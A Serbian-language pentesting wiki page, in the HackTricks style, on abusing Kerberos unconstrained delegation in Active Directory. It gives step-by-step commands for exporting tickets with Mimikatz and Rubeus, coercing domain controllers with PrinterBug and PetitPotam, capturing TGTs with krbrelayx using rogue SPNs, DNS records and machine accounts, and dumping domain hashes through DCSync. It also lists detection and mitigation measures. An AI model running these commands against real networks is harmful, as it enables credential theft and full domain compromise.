# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Неограничена делегација

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Неограничена делегација

Ово је функција коју администратор домена може да подеси за било који **рачунар** у домену. Затим, сваки пут када се **корисник пријави** на рачунар, **копија TGT-а** тог корисника биће **послата унутар TGS-а** који обезбеђује DC **и сачувана у меморији у LSASS-у**. Дакле, ако имате администраторске привилегије на рачунару, моћи ћете да **извучете тикете и имитирате кориснике** на било ком рачунару.

Дакле, ако се администратор домена пријави на рачунар са активираном функцијом „Unconstrained Delegation“, а ви имате локалне администраторске привилегије на том рачунару, моћи ћете да извучете тикет и имитирате администратора домена било где (ескалација привилегија у домену).

Можете **пронаћи објекте рачунара са овим атрибутом** тако што ћете проверити да ли атрибут [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) садржи [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>). То можете да урадите помоћу LDAP филтера ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’, што и ради powerview:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Učitajte tiket administratora (ili korisnika-žrtve) u memoriju pomoću alata **Mimikatz** ili **Rubeus za** [**prosleđivanje tiketa**](pass-the-ticket.md).\
Више информација: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**Више информација о неограниченој делегацији на ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Изнуђивање аутентификације**

Ако нападач успе да **компромитује рачунар на ком је дозвољена „Unconstrained Delegation“**, могао би да **превари** **сервер за штампање** да се **аутоматски пријави** на њега и **сачува TGT** у меморији сервера.\
Затим би нападач могао да изведе **напад Pass the Ticket ради имитирања** налога рачунара сервера за штампање.

Да би се сервер за штампање пријавио на било који рачунар, можете да употребите [**SpoolSample**](https://github.com/leechristensen/SpoolSample):

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

Ако је TGT од контролера домена, могли бисте да изведете [**DCSync напад**](acl-persistence-abuse/index.html#dcsync) и добијете све хешеве са DC-а.\
[**Више информација о овом нападу на ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Овде пронађите друге начине за **изнуђивање аутентификације:**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Ради и било који други механизам принуде који наведе жртву да се аутентификује помоћу **Kerberos-а** на вашем хосту са неограниченом делегацијом. У савременим окружењима то често значи замену класичног тока PrinterBug-а алатима **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** или механизмом принуде заснованим на **WebClient/WebDAV-у**, у зависности од тога која је RPC површина доступна.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Злоупотреба корисничког/сервисног налога са неограниченом делегацијом

Неограничена делегација **није ограничена на објекте рачунара**. И **кориснички/сервисни налог** може бити конфигурисан са атрибутом `TRUSTED_FOR_DELEGATION`. У том случају, практични услов је да налог мора да прима Kerberos сервисне тикете за **SPN који поседује**.

To omogućava 2 veoma česta načina napada:

1. Kompromitujete lozinku/heš **korisničkog naloga** sa neograničenom delegacijom, a zatim tom istom nalogu **dodate SPN** .
2. Nalog već ima jedan ili više SPN-ova, ali jedan od njih upućuje na **zastarelo/isključeno ime hosta**; dovoljno je ponovo kreirati nedostajući **DNS A zapis** da biste preoteli tok autentifikacije, bez izmene skupa SPN-ova.<sup>[[8]](#references)</sup>

Minimalni tok rada na Linuxu:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Ovo je naročito korisno kada je principal sa neograničenom delegacijom **servisni nalog** , a imate samo njegove akreditive, ne i mogućnost izvršavanja koda na hostu pridruženom domenu.
- Ako ciljni korisnik već ima **zastareli SPN**, ponovno kreiranje odgovarajućeg **DNS zapisa** može biti manje upadljivo nego upisivanje novog SPN-a u AD.
- Novije tehnike usmerene na Linux koriste `addspn.py`, `dnstool.py`, `krbrelayx.py` i jedan mehanizam za iznuđivanje autentifikacije; za dovršetak ovog niza koraka nije potrebno pristupiti Windows hostu.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Zloupotreba neograničene delegacije pomoću računara koji je napravio napadač

Savremeni domeni često imaju `MachineAccountQuota > 0` (podrazumevano 10), što svakom autentifikovanom principalu omogućava da kreira do N računarskih objekata. Ako imate i privilegiju tokena `SeEnableDelegationPrivilege` (ili ekvivalentna prava), možete podesiti novokreirani računar tako da mu se veruje za neograničenu delegaciju i prikupljati dolazne TGT-ove sa privilegovanih sistema.<sup>[[1]](#references)</sup>

Ток на високом нивоу:

1) Kreirajte računar koji kontrolišete

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Omogućite razrešavanje lažnog imena hosta unutar domena

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Uključite neograničenu delegaciju na računaru pod kontrolom napadača

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Zašto ovo funkcioniše: uz neograničenu delegaciju, LSA na računaru sa omogućenom delegacijom kešira dolazne TGT-ove. Ako prevarite kontroler domena ili privilegovani server da se autentifikuje na vaš lažni host, njegov mašinski TGT će biti sačuvan i moći ćete da ga izvezete.

4) Pokrenite krbrelayx u režimu izvoza i pripremite Kerberos materijal

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Iznudite autentifikaciju kontrolera domena/servera prema svom lažnom hostu

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

krbrelayx će sačuvati ccache datoteke kada se računar autentifikuje, na primer:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Upotrebite uhvaćeni mašinski TGT kontrolera domena za DCSync

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Napomene i zahtevi:

- `MachineAccountQuota > 0` omogućava kreiranje računara bez privilegija; u suprotnom su vam potrebna izričita prava.
- Za podešavanje vrednosti `TRUSTED_FOR_DELEGATION` na računaru potrebna je privilegija `SeEnableDelegationPrivilege` (ili administratorska prava na domenu).
- Obezbedite razrešavanje imena vašeg lažnog hosta (DNS A zapis) kako bi kontroler domena mogao da mu pristupi koristeći FQDN.
- Za iznuđivanje je potreban odgovarajući vektor (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN itd.). Ako je moguće, onemogućite ih na kontrolerima domena.
- Ako je nalog žrtve označen kao **„Nalog je osetljiv i ne može se delegirati”** ili je član grupe **Protected Users**, prosleđeni TGT neće biti uključen u servisni tiket, pa ovaj lanac neće omogućiti dobijanje TGT-a koji se može ponovo upotrebiti.<sup>[[9]](#references)</sup>
- Ako je na klijentu/serveru koji obavlja autentifikaciju omogućen **Credential Guard** , Windows blokira **Kerberos neograničenu delegaciju**, zbog čega putevi prinude koji bi inače bili validni mogu da ne uspeju iz perspektive operatera.

Ideje za detekciju i ojačavanje bezbednosti:

- Generišite upozorenje za događaj ID 4741 (kreiran je računarski nalog) i 4742/4738 (izmenjen je računarski/korisnički nalog) kada je postavljen UAC `TRUSTED_FOR_DELEGATION`.
- Pratite neuobičajena dodavanja DNS A zapisa u zoni domena.
- Pratite nagli porast događaja 4768/4769 sa neočekivanih hostova i autentifikacije kontrolera domena na hostovima koji nisu kontroleri domena.
- Ograničite `SeEnableDelegationPrivilege` na najmanji mogući broj korisnika, postavite `MachineAccountQuota=0` gde je to izvodljivo i onemogućite Print Spooler na kontrolerima domena. Nametnite potpisivanje LDAP-a i povezivanje kanala.

### <span class="translation-source-anchor" id="mitigation"></span>Ублажавање ризика

- Ograničite prijavljivanje DA/Admin naloga na određene servise
- Za privilegovane naloge postavite opciju „Nalog je osetljiv i ne može se delegirati”.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [HTB: Delegate — SYSVOL akreditivi → ciljano Kerberoast napadanje → neograničena delegacija → DCSync do DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – Kompromitovanje domena putem neograničene delegacije](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (fork CME-a)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Neograničena delegacija u Active Directory-ju](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Bezbednosna grupa Protected Users](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – Kompromitovanje domena putem servera za štampanje kontrolera domena i Kerberos delegacije](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
